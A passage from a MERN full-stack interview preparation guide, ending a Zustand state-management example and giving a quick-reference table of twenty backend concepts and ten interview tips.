  loading: false,
  
  fetchProducts: async () => {
    set({ loading: true });
    const res = await axios.get('/api/products');
    set({ products: res.data, loading: false });
  },
  
  addProduct: (product) => set((state) => ({
    products: [...state.products, product]
  }))
}));

// Usage:
function ProductList() {
  const { products, loading, fetchProducts } = useStore();
  useEffect(() => { fetchProducts(); }, []);
}

// RECOMMENDATION:
// Small app → useState + Context
// Medium app → Zustand
// Large enterprise app → Redux Toolkit
```

---

## Quick Reference: Top 20 Must-Know Concepts

| # | Topic | One-Line Answer |
|---|-------|-----------------|
| 1 | Pagination | Use cursor-based for large datasets, offset for small |
| 2 | Indexing | Index fields used in filter, sort, and join operations |
| 3 | JWT Refresh | Short-lived access (15min) + long-lived refresh (7d) tokens |
| 4 | Rate Limiting | express-rate-limit + Redis store for distributed systems |
| 5 | File Upload | Presigned S3 URLs for large files, multer for small |
| 6 | Caching | Multi-layer: In-memory → Redis → Database |
| 7 | Worker Threads | Offload CPU-heavy tasks to prevent event loop blocking |
| 8 | Circuit Breaker | Stop calling failed services, return fallback |
| 9 | Docker | Containerize for consistent environments |
| 10 | CI/CD | GitHub Actions: lint → test → build → deploy |
| 11 | Monitoring | Structured logs + APM (Sentry/Datadog) + Health checks |
| 12 | Security | Helmet + CORS + Rate limit + Input validation + HTTPS |
| 13 | Error Handling | Centralized middleware + custom error classes |
| 14 | Database Design | Embed for 1:few, Reference for 1:many |
| 15 | API Versioning | URL-based (/v1/, /v2/) for breaking changes |
| 16 | Transactions | Use for multi-document operations (order + stock) |
| 17 | WebSockets | Use for real-time features (chat, notifications) |
| 18 | Message Queues | Bull/RabbitMQ for async processing (emails, reports) |
| 19 | Scaling | Horizontal + Stateless + Shared state in Redis |
| 20 | Testing | Unit (Jest) + Integration (Supertest) + E2E (Cypress) |

---

## Interview Tips

1. **Always explain with a real example** from your project
2. **Mention trade-offs** — every solution has pros and cons
3. **Start with the simplest solution**, then mention advanced alternatives
4. **Use numbers** — "reduced response time from 2.5s to 200ms" sounds impressive
5. **Admit what you don't know** — "I haven't used X, but I would approach it by..."
6. **Ask clarifying questions** — "What's the expected scale?" "Is this a read-heavy or write-heavy system?"
7. **Think out loud** — Interviewers care about your thought process
8. **Practice system design** — Draw architecture diagrams
9. **Know your project deeply** — Be ready to defend every technical decision
10. **Stay calm** — It's okay to take 10 seconds to think before answering

---

*Last Updated: August 2026*
*Prepared for Full Stack (MERN) Developer Interviews*
